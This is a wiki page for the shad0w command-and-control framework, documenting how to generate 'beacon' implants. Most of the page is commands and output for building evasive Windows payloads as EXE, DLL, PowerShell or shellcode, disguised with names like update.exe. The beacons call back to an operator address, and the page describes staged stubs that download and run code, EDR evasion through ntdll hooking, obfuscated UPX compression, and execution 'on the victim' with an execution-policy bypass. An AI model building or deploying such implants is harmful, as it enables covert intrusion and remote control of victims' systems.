* [Payload](https://github.com/bats3c/shad0w/wiki/Beacons#payload)  
* [Address](https://github.com/bats3c/shad0w/wiki/Beacons#address)  
* [Port](https://github.com/bats3c/shad0w/wiki/Beacons#port)  
* [Jitter](https://github.com/bats3c/shad0w/wiki/Beacons#jitter)  
* [Format](https://github.com/bats3c/shad0w/wiki/Beacons#format)  
* [Output](https://github.com/bats3c/shad0w/wiki/Beacons#output)  
* [No Shrink](https://github.com/bats3c/shad0w/wiki/Beacons#no-shrink)  
* [Debug Mode](https://github.com/bats3c/shad0w/wiki/Beacons#debug-mode)  
* [Examples](https://github.com/bats3c/shad0w/wiki/Beacons#examples)
***

shad0w implants are called beacons. There are two types of beacons:
* Secure beacons are designed to operate in environments where it is vital to remain undetected.
* Insecure beacons are for environments where security is much more relaxed.

```
shad0w beacon --help
usage: shad0w beacon [-h] -p PAYLOAD -H ADDRESS [-P PORT] [-j JITTER] -f {raw,exe,psh,dll} -o OUT [-n] [-d]

optional arguments:
  -h, --help            show this help message and exit
  -p PAYLOAD, --payload PAYLOAD
                        Beacon payload to use
  -H ADDRESS, --address ADDRESS
                        Address the beacon will connect to
  -P PORT, --port PORT  Port the beacon will connect on
  -j JITTER, --jitter JITTER
                        Jitter the beacon should use when connecting back
  -f {raw,exe,psh,dll}, --format {raw,exe,psh,dll}
                        Format to store the beacon payload as
  -o OUT, --out OUT     File to store the beacon in
  -n, --no-shrink       Leave the file at its final size, do not attempt to shrink it
  -d, --debug           Start debug mode
```

Beacons have two payload options:
* Staged payloads only contain a stub, which will download and execute the rest of the payload.
* Static payloads are self contained and store all the beacon code inside. This will cause the payload to be much larger in size.

There is also support for Metasploit reverse_https stagers, which will be covered in more detail later.

### Payload

Use the -p flag to set the payload. The format consists of arch/os/secure or static.

To generate a 64-bit Windows secure staged beacon, use `x64/windows/secure`.  
To generate a 64-bit Windows static beacon, use `x64/windows/secure/static`. 

Currently there is only support for 64-bit Windows. In the future, there will be a much wider range of architectures and operating systems supported.

### Address

The IP address or domain that the beacon will callback to. This can either be a redirector or the C2 depending on your tradecraft. This option is set with the -H flag.

### Port

The port that the beacon will call back on. By default, this is set to 443. This option can be changed with the -P flag.

### Jitter

The delay between callbacks that the beacon will make. By default, this is set to 1 second. This option can be changed with the -j flag.

### Format

The format of the beacon. Currently there are 4 different formats: EXE, DLL, PowerShell and shellcode. They correspond to exe, dll, psh and raw respectively. This option is set with the -f flag.

### Output

The file used to store the generated beacon. This option is set with the -o flag.

### No Shrink

Because of the JSON library that the beacons use, the file size can be quite large. To reduce the file size, the EXE will be compressed via [UPX](https://upx.github.io). Obfuscation methods are then leveraged to hide the fact that UPX was used. This option is set with the -n flag.

### Debug Mode

To compile the beacon in debug mode, use the -d flag.

### Examples

* Generate a 64-bit Windows secure staged beacon in EXE format.

```
shad0w beacon -p x64/windows/secure -f exe -H 192.168.0.20 -o update-staged.exe
The secure payload makes heavy use of new Windows features and ntdll API hooking. This can
make the payload a lot more resistant to EDR products, but can also make it more unstable.
It has been tested on:
    x64 Windows 8.1, x64 Windows 10 (Pro & Enterprise)
    x64 Windows Server 2019
It may work on other systems as well.

[+] Created update.exe (340992 bytes)
```

* Generate a 64-bit Windows secure static beacon in EXE format.

```
shad0w beacon -p x64/windows/secure/static -f exe -H 192.168.0.20 -o update.exe
The secure payload makes heavy use of new Windows features and ntdll API hooking. This can
make the payload a lot more resistant to EDR products, but can also make it more unstable.
It has been tested on:
    x64 Windows 8.1, x64 Windows 10 (Pro & Enterprise)
    x64 Windows Server 2019
It may work on other systems as well.

Static payloads can be very large and much easier to detect. For use in droppers, loaders, 
exploits, etc, staged payloads are recommended as they are much smaller and easier to use.

[+] Created update.exe (379392 bytes)
```

* Generate a 64-bit Windows secure static beacon in DLL format.  
Size: 753648 bytes  
This payload can be used for persistence or DLL hijacking.

```
shad0w beacon -p x64/windows/secure/static -f dll -H 192.168.0.20 -o update.dll
The secure payload makes heavy use of new Windows features and ntdll API hooking. This can
make the payload a lot more resistant to EDR products, but can also make it more unstable.
It has been tested on:
    x64 Windows 8.1, x64 Windows 10 (Pro & Enterprise)
    x64 Windows Server 2019
It may work on other systems as well.

Static payloads can be very large and much easier to detect. For use in droppers, loaders, 
exploits, etc, staged payloads are recommended as they are much smaller and easier to use.

[+] Created update.dll (462320 bytes)
``` 

To execute locally on the victim: 

```
C:\Users\lee\Downloads>rundll32 update.dll,x
```

You will see a pop-up error message. If you click on OK, you will lose your beacon.  
This execution method is just for testing the payload and is not for use in the real world. 

* Generate a secure static beacon in PowerShell format.  
Size: 3263906 bytes

```
shad0w beacon -p x64/windows/secure/static -H 192.168.0.20 -f psh -o update.ps1
```

To execute locally on the victim: 

```
C:\Users\lee\Downloads>powershell -nop -exec bypass
PS C:\Users\lee\Downloads>.\update.ps1
```

* Generate a secure static beacon in shellcode format.  
Size: 661664 bytes

```
shad0w beacon -p x64/windows/secure/static -H 192.168.0.20 -f raw -o update.bin
```

* Generate a secure staged beacon in shellcode format.  
Size: 336080 bytes

```
shad0w beacon -p x64/windows/secure -H 192.168.0.20 -f raw -o update-staged.bin
```
